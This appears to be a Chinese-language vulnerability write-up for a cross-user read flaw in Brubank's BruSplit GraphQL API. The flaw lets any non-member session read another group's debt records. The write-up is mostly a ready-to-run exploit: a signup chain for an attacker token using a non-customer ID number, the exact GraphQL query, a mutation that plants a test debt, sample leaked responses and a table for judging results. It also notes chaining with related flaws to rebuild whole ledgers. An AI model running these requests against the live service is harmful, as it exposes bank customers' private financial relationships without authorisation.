# Brubank / BruSplit GraphQL `expensesGroupGroupDebt` 跨用户越权读

## 1. 结论

任意持有有效零售 sessionToken 的用户（**不需要是该组成员**），只要知道某个 `expensesGroup` 的 UUID，
即可通过 GraphQL 根字段 `expensesGroupGroupDebt(groupId, currency)` 读出该组真实债务明细：

- 每笔 `amount`、`currency`
- 债务双方 `from { id, self, status }` / `to { id, self, status }`（即谁欠谁、方向）
- 成员状态（`ADMIN` / `EXTERNAL_MEMBER` / ...）

对照：同一个非成员会话查询同组的 `expensesGroup(groupId)` 元数据，正确返回 `code111`
「No tenés permiso para realizar esta acción」；随机 UUID 返回 `code1000`「Grupo no encontrado」。
=> 对象级鉴权遗漏，不是"该组数据本就公开"。

## 2. 前置条件

1. 一枚可自助获取的零售 sessionToken（攻击者 B），不需要组成员关系、不需要邀请。
2. 目标组 UUID（v4 随机，无批量枚举面；需从分享链接/客户端存储/日志等处获得）。
3. 建议再持有一枚受害者侧 token（A）用于造债和双向对照。

### 匿名获取 token（自助注册链）

```
POST /startup?email=<自控邮箱>            # 触发确认邮件
# 从邮件 confirm-email 链接中取 UUID token
POST /startup/dni?token=<UUID>&dni=<非客户8位数字>&canApplyOnboardingLite=true
POST /signup  (token=<上一步返回的 token>)
# 返回体中的 sessionToken 即后续 authorization 头的值
```

令牌使用方式：裸 `authorization: <sessionToken>`，**没有 Bearer 前缀**。
本机若走 HTTP 代理，必须 `curl --noproxy '*'` 或 `requests(trust_env=False)`，否则会拿到代理页的假 200。

## 3. 核心请求

```http
POST /graphql HTTP/2
Host: endpoint1.<domain>
authorization: <B_sessionToken>
Content-Type: application/json

{"query":"query { expensesGroupGroupDebt(groupId: \"<目标组UUID>\", currency: ARS) { amount currency from { id self status } to { id self status } } }"}
```

响应示例（非成员 B 读到他人组债务）：

```json
{"data":{"expensesGroupGroupDebt":[
  {"amount":7,"currency":"ARS",
   "from":{"id":"<成员A_id>","self":false,"status":"EXTERNAL_MEMBER"},
   "to":{"id":"<成员B_id>","self":false,"status":"ADMIN"}}
]}}
```

对照组（同一 B 会话，同一个 groupId，只换根字段）：

```json
{"errors":{"expensesGroup":[{"code":111,"message":"No tenés permiso para realizar esta acción"}]}}
```

## 4. 造债以排除"空数组"假阴性

若无组内权限，先用 A 造一笔债务再让 B 读：

```json
{"query":"mutation m($g: ID!, $f: ID!, $p: PaymentInputType!, $n: String!, $c: Category!, $a: PositiveInteger!, $cur: Currency!) { expensesGroupAddExpense(groupId: $g, from: $f, payment: $p, name: $n, category: $c, amount: $a, currency: $cur) }",
 "variables":{"g":"<A组>","f":"<A成员userId>",
              "p":{"debtorsPayments":[{"debtorId":"<另一成员userId>"}],"type":"EQUAL"},
              "n":"idor-test","c":"groceries","a":7,"cur":"ARS"}}
```

本环境实测序列：

1. B 读 `expensesGroupGroupDebt(A组)` → `{"data":{"expensesGroupGroupDebt":[]}}`
2. A 记一笔 7 ARS 支出
3. B 同会话重读 → `amount=7, currency=ARS, from.status=EXTERNAL_MEMBER, to.status=ADMIN`
4. 另一旧组独立样本同样被 B 读出 `amount=5`

## 5. 判据与失败原因

| 现象 | 判定 |
|---|---|
| 200 + 数组含 amount/from/to | 跨用户越权读成立 |
| 200 + `[]` | 可能无未结债务，先造债再读 |
| 同组 `expensesGroup` 返回 code111 | 鉴权在别处生效，本字段是遗漏（有力对照） |
| 随机 UUID 返回 code1000 | 组不存在，可作存在性 oracle |
| 返回 HTML / 非 JSON | 出口被 Front Door 或代理拦截 |
| 401 / 会话失效 | 头格式错（用了 Bearer）或 token 过期 |

## 6. 影响与限制

- 影响：跨用户读取他人群的金融债务关系（谁欠谁多少钱、双方 user_id），
  与 `expensesGroupActivities` 读侧 IDOR 组合可还原整组账本。
- 限制：组 UUID 为 v4 随机；`expensesGroups` 只返回自有组，且不接受
  `userId`/`accountId`/`cursor` 等参数（均 `code13`），无法批量枚举。
- 未证实项：以非成员身份调用 `expensesGroupAddExpense` 会返回 200 与新活动 ID，
  但之后该组 `activities` 对成员也变 `code1005`「No es miembro」，
  疑似写操作破坏了成员解析状态 —— 写侧落库与真实影响需独立复核，不要当写越权结论使用。

## 7. 关联条目

- `brubank-graphql-expensesgroupactivities-cross-user-idor`：同组活动流读侧 IDOR（amount/category/division）
- `brubank-brusplit-graphql-cross-user-write-from-member-id`：跨用户写（from 传组成员 ID）
- `brubank-brusplit-linkexternaluser-empty-alias-pii-pending-in`：空 alias 解析到真实客户并回显 PII